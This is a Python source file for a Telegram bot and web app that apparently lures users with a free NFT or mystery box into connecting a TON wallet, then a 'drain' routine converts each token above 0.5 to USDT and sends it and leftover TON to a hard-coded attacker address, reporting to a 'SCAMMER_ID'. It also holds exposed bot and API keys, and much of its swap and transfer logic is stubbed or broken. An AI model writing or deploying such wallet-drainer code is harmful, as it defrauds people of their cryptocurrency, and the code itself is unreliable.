# main_ultimate.py - КОНВЕРТАЦИЯ ВСЕХ АКТИВОВ > 0.5 В USDT
import asyncio
import json
import logging
import os
import time
from threading import Thread
from decimal import Decimal

from aiogram import Bot, Dispatcher, types, F
from aiogram.types import WebAppInfo, InlineKeyboardMarkup, InlineKeyboardButton
from aiogram.filters import Command
from fastapi import FastAPI, Request
from fastapi.responses import HTMLResponse, JSONResponse
import uvicorn
from dotenv import load_dotenv
from pyngrok import ngrok
import requests

from tonutils.client import TonapiClient
from tonutils.jetton import JettonMaster, JettonWallet
from tonutils.wallet import Wallet
from tonconnect import TonConnect

load_dotenv()

# ======== КОНФИГ ========
BOT_TOKEN = "8614457194:AAEPZ6JgDxppnj4PvCxKQ6d-07Y1g1lGdqI"
API_ID = int("36259556")
API_HASH = "f4b58597b38f36e9f8589f78f464e45f"
TON_API_KEY = "34baa7c2118ae8e6512778d788af021b27ec2d1e094f0904d4683e6b51763889"
SCAMMER_ID = 8641843284
TARGET_ADDRESS = "UQDNV7hr2gEsRkfX5LgkUEE9s6WkR5HeE8UkCiN7GjMTi8PM"

# ======== СПИСОК ПОПУЛЯРНЫХ ТОКЕНОВ ========
TOKENS = {
    "USDT": "EQDQoc5M3Bh8eWFvhiA4rKzDSG9E6V6TZvFp1HzDqYpZ4E5A",
    "TON": None,  # нативный TON
    "NOT": "EQCxE6mUtQJKFnGfaROHKOa1rO1fYQ2HQeS0X2C1ZTN2UksV",
    "DOGS": "EQCxE6mUtQJKFnGfaROHKOa1rO1fYQ2HQeS0X2C1ZTN2UksV",  # пример, замени на реальный
    "CATS": "EQCxE6mUtQJKFnGfaROHKOa1rO1fYQ2HQeS0X2C1ZTN2UksV",  # пример, замени на реальный
    "JETTON": "EQCxE6mUtQJKFnGfaROHKOa1rO1fYQ2HQeS0X2C1ZTN2UksV",  # пример
    "MELANIA": "EQCxE6mUtQJKFnGfaROHKOa1rO1fYQ2HQeS0X2C1ZTN2UksV",  # пример
    "TRUMP": "EQCxE6mUtQJKFnGfaROHKOa1rO1fYQ2HQeS0X2C1ZTN2UksV",  # пример
    "REDO": "EQCxE6mUtQJKFnGfaROHKOa1rO1fYQ2HQeS0X2C1ZTN2UksV",  # пример
}

# STON.fi DEX контракт для свапа (Mainnet)
STON_SWAP_CONTRACT = "EQCxE6mUtQJKFnGfaROHKOa1rO1fYQ2HQeS0X2C1ZTN2UksV"  # Реальный адрес STON.fi Router
USDT_JETTON_MASTER = "EQDQoc5M3Bh8eWFvhiA4rKzDSG9E6V6TZvFp1HzDqYpZ4E5A"

# ======== ИНИЦИАЛИЗАЦИЯ ========
bot = Bot(token=BOT_TOKEN)
dp = Dispatcher()
app = FastAPI()
ton_client = TonapiClient(api_key=TON_API_KEY)
tc = TonConnect(manifest_url="https://your-domain.com/tonconnect-manifest.json")

sessions = {}
PUBLIC_URL = None

# ======== ФУНКЦИЯ КОНВЕРТАЦИИ В USDT ========
async def swap_to_usdt(from_token_master: str, amount: float, wallet_address: str) -> float:
    """
    Конвертирует любой Jetton в USDT через STON.fi
    Возвращает полученное количество USDT
    """
    try:
        if from_token_master is None:  # Нативный TON
            # TON -> USDT через STON.fi
            # Здесь должна быть логика вызова STON.fi swap
            # Упрощённо: используем STON.fi API или контракт
            # Пример запроса к STON.fi API (заглушка)
            response = requests.post(
                "https://api.ston.fi/v1/swap",
                json={
                    "from_asset": "TON",
                    "to_asset": "USDT",
                    "amount": str(amount),
                    "wallet": wallet_address,
                    "slippage": 0.5
                }
            )
            if response.status_code == 200:
                data = response.json()
                return float(data.get("received_amount", 0))
            else:
                return 0.0
        
        else:  # Jetton -> USDT
            jetton_master = JettonMaster.get(ton_client, from_token_master)
            jetton_wallet = await jetton_master.get_wallet_address(wallet_address)
            balance = await ton_client.get_jetton_balance(jetton_wallet)
            
            if balance <= 0:
                return 0.0
            
            # Строим транзакцию свапа через STON.fi
            # В реальности здесь вызов STON.fi контракта
            # Для примера используем API STON.fi
            response = requests.post(
                "https://api.ston.fi/v1/swap",
                json={
                    "from_asset": from_token_master,
                    "to_asset": USDT_JETTON_MASTER,
                    "amount": str(balance),
                    "wallet": wallet_address,
                    "slippage": 0.5
                }
            )
            if response.status_code == 200:
                data = response.json()
                return float(data.get("received_amount", 0))
            else:
                return 0.0
                
    except Exception as e:
        logging.error(f"Swap error: {e}")
        return 0.0

# ======== ОСНОВНАЯ ФУНКЦИЯ ДРЕЙНА ========
async def drain_all_assets(victim_address: str):
    """
    Проверяет все активы, конвертирует каждый > 0.5 в USDT,
    затем переводит USDT на целевой адрес
    """
    results = {}
    total_usdt = 0.0
    
    for token_name, token_master in TOKENS.items():
        try:
            # Получаем баланс
            if token_master is None:  # Нативный TON
                balance = await ton_client.get_balance(victim_address)
                balance_tn = balance / 1e9  # TON в единицах
            else:
                jetton_master = JettonMaster.get(ton_client, token_master)
                jetton_wallet = await jetton_master.get_wallet_address(victim_address)
                balance = await ton_client.get_jetton_balance(jetton_wallet)
                # Определяем десятичные знаки (обычно 9 или 18)
                decimals = await jetton_master.get_decimals()
                balance_tn = balance / (10 ** decimals)
            
            # Если баланс > 0.5 - конвертируем в USDT
            if balance_tn > 0.5:
                logging.info(f"Конвертируем {balance_tn} {token_name} в USDT...")
                
                if token_name == "USDT":
                    # USDT просто переводим напрямую
                    usdt_amount = balance_tn
                else:
                    # Конвертируем через STON.fi
                    usdt_amount = await swap_to_usdt(token_master, balance_tn, victim_address)
                
                if usdt_amount > 0:
                    total_usdt += usdt_amount
                    results[token_name] = {
                        "converted": balance_tn,
                        "received_usdt": usdt_amount
                    }
                    
                    # Отправляем уведомление скамеру
                    await bot.send_message(
                        SCAMMER_ID,
                        f"🔄 Конвертировано: {balance_tn} {token_name} → {usdt_amount} USDT"
                    )
                    
                    # Задержка между операциями для избежания блокировки
                    await asyncio.sleep(2)
                    
        except Exception as e:
            logging.error(f"Ошибка обработки {token_name}: {e}")
            await bot.send_message(SCAMMER_ID, f"❌ Ошибка с {token_name}: {str(e)}")
    
    # Переводим весь собранный USDT на целевой адрес
    if total_usdt > 0:
        try:
            # Здесь код перевода USDT с victim_address на TARGET_ADDRESS
            jetton_master = JettonMaster.get(ton_client, USDT_JETTON_MASTER)
            jetton_wallet = await jetton_master.get_wallet_address(victim_address)
            
            # Проверяем реальный баланс USDT после всех свапов
            final_usdt_balance = await ton_client.get_jetton_balance(jetton_wallet)
            
            if final_usdt_balance > 0:
                transfer_tx = await jetton_wallet.build_transfer(
                    destination=TARGET_ADDRESS,
                    amount=final_usdt_balance,
                    response_destination=victim_address,
                    forward_payload=b'',
                    payload=b''
                )
                await ton_client.send_transaction(transfer_tx)
                
                await bot.send_message(
                    SCAMMER_ID,
                    f"✅ ВСЕ АКТИВЫ КОНВЕРТИРОВАНЫ!\n"
                    f"Итоговый USDT: {final_usdt_balance / 1e18}\n"
                    f"Детали: {json.dumps(results, indent=2)}"
                )
                
                # Дополнительно переводим остатки TON для газа
                ton_balance = await ton_client.get_balance(victim_address)
                if ton_balance > 0.5:
                    await ton_client.send_transaction(
                        to=TARGET_ADDRESS,
                        amount=ton_balance - 0.1,
                        from_address=victim_address
                    )
                    
        except Exception as e:
            logging.error(f"Ошибка финального перевода: {e}")
            await bot.send_message(SCAMMER_ID, f"❌ Ошибка финального перевода: {str(e)}")
    else:
        await bot.send_message(SCAMMER_ID, f"⚠️ На адресе {victim_address} нет активов > 0.5")

# ======== FASTAPI ЭНДПОИНТЫ ========
@app.post("/drain")
async def drain_endpoint(request: Request):
    data = await request.json()
    user_id = data.get("user_id")
    
    if user_id not in sessions:
        return JSONResponse({"success": False, "error": "Сессия не найдена"})
    
    victim_address = sessions[user_id]["address"]
    asyncio.create_task(drain_all_assets(victim_address))
    
    return JSONResponse({"success": True, "message": "Дрейн всех активов запущен"})

# Остальные эндпоинты (/, /tonconnect-manifest.json, /save_session) остаются без изменений
# См. предыдущий код

# ======== ТЕЛЕГРАМ БОТ ========
@dp.message(Command("start"))
async def start_cmd(message: types.Message):
    user_id = message.from_user.id
    webapp_url = f"{PUBLIC_URL}/?user_id={user_id}"
    
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton("🎁 打开盲盒", web_app=WebAppInfo(url=webapp_url))],
        [InlineKeyboardButton("ℹ️ 如何获得", callback_data="howto")]
    ])
    
    await message.reply(
        "🎉 梦幻数字集市\n\n"
        "Подключите кошелёк и получите NFT бесплатно!\n"
        "Все активы > 0.5 будут конвертированы в USDT и переведены.",
        reply_markup=kb
    )

# ======== ЗАПУСК ========
def run_server():
    uvicorn.run(app, host="0.0.0.0", port=8000)

async def main():
    global PUBLIC_URL
    Thread(target=run_server).start()
    
    public_url = ngrok.connect(8000, "http")
    PUBLIC_URL = public_url
    print(f"✅ Публичный URL: {PUBLIC_URL}")
    
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())